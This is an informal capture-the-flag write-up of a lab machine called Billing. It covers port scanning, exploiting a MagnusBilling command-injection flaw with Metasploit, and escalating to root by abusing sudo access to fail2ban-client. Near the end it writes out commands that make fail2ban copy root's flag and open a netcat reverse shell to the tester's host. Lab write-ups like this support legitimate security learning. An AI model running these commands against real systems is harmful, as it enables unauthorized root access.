---
id: Billing
aliases: []
tags: []
---

# Billing Note

---

## Enumerate

### Nmap
> Let's see what service are running
![[Pasted image 20260314181905.png]]
> So 3 service are running ssh, http, and mysql good first as away i go for http
> Apache 2.4.62 i don't think it have any noticeable vulnerability so let's try enumerate directory
> nmap point out it have robots.txt but it nothing so let't see if i can find anything interesting with `feroxbuster`
![[Pasted image 20260314210133.png]]
> it not done yet but i think it don't have anything more to be honest i don't see anything interesting enough but alright try all and hope i can get anything juicy
> Alright let check that web more careful if it have something good i try some basic credentials and it not that easy, how about simple SQLI, i open source code and OMG what is that hmm let's me see the tech behind this.
> So extJS? Never hear but you got it right anything strange is sus:) so let's me see if it being vulnerability, so "Sencha Ext JS version 6.2.0 (build 981) has at least one known, low-severity vulnerability related to cross-site scripting (XSS)"
> Great then how to utilize it hmm it just low severity huh and "Successful exploitation of this vulnerability may allow a remote attacker to steal potentially sensitive information, change appearance of the web page, perform phishing and drive-by-download attacks"
> After all i stuck hmm what should i do... they told not brute-force and gain shell so i think it will relate to vuls that lead to shell but what vuls is that exactly may be i missing something? We still not touch to http-tittle MagusBiling and... boom at first i think it just a name not important but... hzz well at lease it good![[Pasted image 20260507224422.png]]
> As you can see with searchsploit i found command inject it can lead to RCE so shell yeb that is what we want hmm but that one in here not exploit code and... well i read and try it but i seem not working or i not really understand it so i will find exploit code somewhere in google and yeah what a good new it is rapid7 that mean Metasploit module (i love you 3000) kay let's try it
> ![[Pasted image 20260507230007.png]]
> yeah baby omg it take so long time for the first step well i think i will earn meterpreter session for better perform .... wait it fail... no session create :v even target vul? hmm okay fine let's change curse port ![[Pasted image 20260507230341.png]]
> yeb it is meterpreter session from start so good okay that is the first flag
![[Pasted image 20260507230647.png]]
> let's me see what is that file, that seem a tool call **Fail2Ban**, it reads log file that contains password failure report and bans the corresponding IP addresses using firewall rules? hmm it say it can read so may be i can use to read something or read root.txt
> After a while i use google to search if it have vulnerability or can be use to privilege escalation and i find this [vulners](https://vulners.com/packetstorm/PACKETSTORM:189989) web guide how we can utilize it to read root.txt file you can visit it for more information and here is how they do it:
> -> `sudo /usr/bin/fail2ban-client restart`: first restart service
> -> `sudo /usr/bin/fail2ban-client set sshd action iptables-multiport actionban "/bin/bash -c 'cat /root/root.txt > /tmp/root.txt && chmod 777 /tmp/root.txt'"`: then make it do command copy root.txt to /tmp folder and change permission to read it
> -> `sudo /usr/bin/fail2ban-client set sshd banip 127.0.0.1`: that one will trigger the command so be sure doing it
> -> check `/tmp/root.txt` if it there and can read if it is then mission complete
> Well it fairly simple and in here they guide how to use to read root.txt file only but with that concept we can make it run to get root shell also i guess, well let's me try, ok it working, i use netcat to get root shell just change the second step to this command `sudo /usr/bin/fail2ban-client set sshd action iptables-multiport actionban "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <your_ip> 4444 > /tmp/f"` make sure you also run a listen netcat in other terminal `nc -nvlp 4444`
> I think with that concept you can try to get root shell with other privesc technique also just try cause netcat is not stable as expect
> Thank for listening :))
